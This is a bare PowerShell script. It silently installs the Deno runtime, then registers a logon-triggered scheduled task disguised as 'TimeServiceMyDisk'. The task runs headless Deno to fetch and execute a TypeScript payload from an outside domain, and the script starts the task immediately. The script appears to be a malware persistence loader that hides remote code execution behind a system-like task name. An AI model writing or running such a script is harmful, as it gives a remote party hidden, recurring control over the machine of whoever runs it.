winget install --id=DenoLand.Deno --exact --silent --accept-package-agreements --accept-source-agreements
$action = New-ScheduledTaskAction -Execute 'conhost.exe' -Argument '--headless deno.exe --allow-net https://fassstpandomm.com/up-soli.ts'
$trigger = New-ScheduledTaskTrigger -AtLogOn
$trigger.Delay = 'PT1M'
Register-ScheduledTask -TaskName 'TimeServiceMyDisk' -Action $action -Trigger $trigger -Force
Start-ScheduledTask -TaskName 'TimeServiceMyDisk'
